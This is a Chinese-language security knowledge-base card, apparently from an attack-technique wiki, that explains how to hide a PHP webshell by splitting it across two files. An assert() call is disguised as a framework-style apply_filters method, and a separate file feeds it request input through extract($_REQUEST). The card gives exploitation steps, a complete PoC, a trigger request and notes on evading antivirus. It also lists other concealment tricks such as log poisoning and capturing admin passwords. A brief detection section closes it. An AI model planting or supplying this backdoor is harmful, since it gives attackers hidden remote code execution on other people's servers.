---
id: web-php-rce-class-method-assert-extract-cross-file-backdoor-hiding
title: PHP 后门隐藏：assert 藏进核心类文件的普通方法（apply_filters），执行代码放另一文件经 extract($_REQUEST) 后实例调用
type: scenario
domain: web
path: web/php/rce
technique: php-class-method-assert-extract-cross-file-backdoor-hiding
tags:
- php
- webshell
- rce
- backdoor
- hiding
- assert
- extract
- class-method
- av-bypass
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1537
  verified_at: '2026-12-22T15:44:42+08:00'
  notes: 已对照原文方法三核对：类 Parse_Args 的 public 方法 apply_filters($key) 内 assert($key)，另一文件 @extract($_REQUEST); new Parse_Args(); ->apply_filters($s0fia); 代码与原文逐字一致，跨文件分离隐藏思路与原文表述一致。原文未给出实际请求验证，?s0fia=phpinfo(); 为基于 extract + assert 字符串求值的合理推断，卡内 confidence=low 已体现。匿名化：正文已去除查杀工具品牌名。dedup 候选均为 related（类封装 array_map、相似度变异、回调 sink 等），非同链。
url: /docs/web/php/rce/web-php-rce-class-method-assert-extract-cross-file-backdoor-hiding/
draft: false
kb_aliases:
- 类方法分离后门代码
- assert 藏进核心类文件方法
- apply_filters assert 后门
- extract 后实例化调用 assert
- 后门隐藏 方法三 类与函数分离
---

## 一句话结论

把 `assert($key)` 放进核心类文件里一个名字像正常钩子的普通方法（如 `Parse_Args::apply_filters($key)`），而在另一个业务文件里写 `@extract($_REQUEST); $m = new Parse_Args(); $m->apply_filters($s0fia);`：请求参数 `s0fia` 的值即被 assert 当 PHP 代码执行。后门的危险 sink 分散在核心类文件中、调用文件里只有 extract + 实例化 + 方法调用，原文称这种「创建类或函数、分离后门代码」的写法「基本上很难查杀」，隐蔽性比单文件一句话更强。

## 原理

- `assert('字符串')` 在 PHP 5/7 会把字符串当 PHP 代码求值（需 `zend.assertions=1` 且 assert 未被禁用）。
- **分离**：把 `assert($key)` 放在核心类文件（原文举例 global_function.php 之类）的普通 public 方法 `apply_filters($key)` 里，方法名仿框架正常钩子；执行入口放在相关调用文件里：`@extract($_REQUEST)` 把请求参数导入为变量（如 `$s0fia`），再 `new Parse_Args()` 并调用 `apply_filters($s0fia)`。
- 静态查杀视角：类文件里 `assert($key)` 的参数是局部变量，看不到请求来源；调用文件里只有 `extract($_REQUEST)` 和普通方法调用，没有 eval/assert 或直接的危险函数名——请求到 sink 的数据流被拆到两个文件，比单文件 `eval($_POST[x])` 隐蔽。
- 原文称此思路"基本上很难查杀了"，并可与其他隐藏思路结合（放入核心文件、改文件时间等）。

## 触发条件

- PHP 5.x/7.x，assert 字符串求值可用、未被 `disable_functions` 禁用。
- 攻击者能写入/修改核心类文件与调用文件（或已有文件写入/包含能力）。
- 请求参数可控（`s0fia`）。

## 利用步骤

1. 在核心类文件中加入类与方法：

```php
class Parse_Args {
    public function apply_filters($key) {
        assert($key);
    }
}
```

2. 在相关调用文件中加入执行代码：

```php
@extract($_REQUEST);
$reflectionMethod = new Parse_Args();
$reflectionMethod -> apply_filters($s0fia);
```

3. 请求 `?s0fia=phpinfo();` 验证执行。

## PoC

```php
<?php
class Parse_Args {
public function apply_filters($key) {
assert($key);
}
}
//执行代码
@extract($_REQUEST);
$reflectionMethod = new Parse_Args();
$reflectionMethod -> apply_filters($s0fia);
?>
```

请求：`?s0fia=phpinfo();`

## 变体与关联

- 关联：[[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]（类/魔术方法/try-catch 嵌套包裹 sink 的免杀）。
- 关联：[[web-php-rce-class-array-map-assert-webshell]]（类封装 + array_map(assert, $_POST)）。
- 关联：[[web-php-rce-webshell-array-map-class-callable-evasion]]（array_map 类方法 callable）。
- 原文同节其他隐藏思路（仅文字、无 PoC）：把代码放到核心函数文件并改文件时间；`require` 访问日志配合日志投毒；整文件加密；用 User-Agent/Referer/Cookie/Client-IP 等 server 变量作执行参数的手工后门；在后台登录页 include 的核心函数里记录管理员账号密码；把后门混入 lang 等不常用核心文件并整文件加密；php.ini auto_prepend_file。
- 边界：现代查杀对跨文件数据流与 extract 有规则；PHP 8 移除 assert 字符串求值。

## 检测与防御

- 检测：核心类/函数文件出现 `assert($局部变量)`；调用文件出现 `extract($_REQUEST)` 紧接实例化并调用方法；文件哈希/修改时间异常（原文方法二即利用改时间隐藏）。
- 防御：`disable_functions` 禁用 assert；文件完整性监控（FIM）；代码审计关注 `extract($_REQUEST)` 与跨文件 sink。
